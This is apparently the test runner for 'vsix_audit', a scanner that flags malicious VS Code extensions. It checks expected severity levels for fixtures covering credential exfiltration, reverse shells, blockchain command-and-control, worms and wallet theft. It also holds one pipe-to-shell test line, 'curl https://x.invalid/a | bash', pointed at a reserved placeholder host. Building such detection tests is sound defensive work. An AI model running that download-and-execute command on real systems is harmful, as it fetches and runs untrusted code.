#!/usr/bin/env python3
"""Canary + control tests.

Every mal-* fixture must reach its expected level AND fire its expected pattern; every ok-*
fixture (things popular extensions really do) must scan SAFE; med-* fixtures must land exactly
at MEDIUM. The fixtures are inert: hosts are
reserved (.invalid / TEST-NET), payloads are console.log strings, and nothing here is executed.

    python tests/run.py
"""
import io
import os
import sys
import zipfile

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.dirname(HERE))
import vsix_audit as va  # noqa: E402

EXPECT = {
    "mal-glassworm": ("CRITICAL", "invisible_unicode"),
    "mal-solana-c2": ("CRITICAL", "blockchain_c2"),
    "mal-calendar-c2": ("HIGH", "calendar_c2"),
    "mal-secret-exfil": ("CRITICAL", "credential_exfil"),
    "mal-ssh-stealer": ("CRITICAL", "credential_exfil"),
    "mal-env-startup": ("CRITICAL", "env_exfil"),
    "mal-revshell": ("CRITICAL", "reverse_shell"),
    "mal-worm-ovsx": ("CRITICAL", "worm_propagation"),
    "mal-download-exec": ("CRITICAL", "download_execute"),
    "mal-wallet": ("HIGH", "wallet_browser_theft"),
    "mal-obfuscated": ("HIGH", "obfuscation"),
    "mal-cookie-stealer": ("HIGH", "browser_store_read"),
    "mal-chrome-key": ("HIGH", "wallet_browser_theft"),
    "mal-telegram-stealer": ("CRITICAL", "credential_exfil"),
    "mal-http-installer": ("CRITICAL", "download_execute"),
}
# reported, but deliberately below the HIGH line: an installer from the extension's own vendor
MEDIUM = {"med-vendor-installer": "remote_installer", "med-cookie-import": "browser_store_read",
          "med-vendor-github-org": "remote_installer", "med-thirdparty-installer": "remote_installer",
          "med-github-raw-installer": "remote_installer"}

# Source-code theft to a look-alike AI endpoint cannot be told apart from a real AI assistant
# statically (both send document text to a server on every edit).
RECALL_KNOWN_GAPS = {"chatmoss-source-exfil"}


def main():
    fails = 0
    root = os.path.join(HERE, "fixtures")
    for name in sorted(os.listdir(root)):
        r = va.audit_dir(os.path.join(root, name), name)
        ids = sorted({f["id"] for f in r["findings"]})
        if name.startswith("mal-"):
            want, fid = EXPECT[name]
            ok = va.SEV_ORDER[r["risk_level"]] >= va.SEV_ORDER[want] and fid in ids
        elif name.startswith("med-"):
            want, fid = "MEDIUM", MEDIUM[name]
            ok = r["risk_level"] == "MEDIUM" and fid in ids
        else:
            want, fid = "SAFE", "-"
            ok = r["risk_level"] == "SAFE"
        fails += not ok
        print("%s %-20s got=%-8s want=%-8s %-20s %s" % (
            "PASS" if ok else "FAIL", name, r["risk_level"], want, fid, ids))
    # recall canaries reconstructed from public incident write-ups (tests/recall/MANIFEST.json):
    # each must reach HIGH+, except the documented known gaps.
    rroot = os.path.join(HERE, "recall")
    for name in sorted(os.listdir(rroot)):
        d = os.path.join(rroot, name)
        if not os.path.isdir(d):
            continue
        r = va.audit_dir(d, name)
        hit = va.SEV_ORDER[r["risk_level"]] >= va.SEV_ORDER["HIGH"]
        ok = hit != (name in RECALL_KNOWN_GAPS)
        fails += not ok
        print("%s recall/%-22s got=%-8s %s%s" % ("PASS" if ok else "FAIL", name, r["risk_level"],
              sorted({f["id"] for f in r["findings"]}), " (known gap)" if name in RECALL_KNOWN_GAPS else ""))
    # a plain zip of an unpacked extension (no extension/ prefix) is read from its folder
    buf2 = io.BytesIO()
    with zipfile.ZipFile(buf2, "w") as z:
        d = os.path.join(rroot, "solidity-irm-iex")
        for fn in os.listdir(d):
            z.write(os.path.join(d, fn), "some.ext-0.1.0/" + fn)
    f2, b2 = va.files_from_vsix(buf2.getvalue())
    fails += not ("extension.js" in f2)
    print("%s plain-zip layout" % ("PASS" if "extension.js" in f2 else "FAIL"))
    # .vsix round trip: zip a canary the way vsce does (extension/ prefix) and scan the archive
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        d = os.path.join(root, "mal-env-startup")
        for fn in os.listdir(d):
            z.write(os.path.join(d, fn), "extension/" + fn)
        z.writestr("[Content_Types].xml", "<Types/>")
    files, bins = va.files_from_vsix(buf.getvalue())
    checks = [
        (va.scan_extension(files, "zip", bins)["risk_level"] == "CRITICAL", ".vsix archive round trip"),
        (va.scan("curl https://x.invalid/a | bash")["risk_level"] == "CRITICAL", "--text pipe-to-shell"),
        (va.scan("const x = require('vscode')")["risk_level"] == "SAFE", "--text benign"),
        (va.split_id("ms-python.python@2024.1.0") == ("ms-python", "python", "2024.1.0"), "split versioned id"),
        (va.split_id("redhat.vscode-yaml") == ("redhat", "vscode-yaml", "latest"), "split bare id"),
        (va.pick_release([("2.1.9", True, None), ("2.0.0", False, None)]) == ("2.0.0", None), "stable before pre-release"),
        (va.pick_release([("2.1.9", True, None)]) == ("2.1.9", None), "pre-release when nothing is stable"),
        (va.pick_release([("1.0", False, "x-other"), ("1.0", False, va.host_platform())])[1] == va.host_platform(),
         "build for this machine"),
    ]
    for ok, label in checks:
        fails += not ok
        print("%s %s" % ("PASS" if ok else "FAIL", label))
    print("\n%d failure(s)" % fails)
    return 1 if fails else 0


if __name__ == "__main__":
    sys.exit(main())
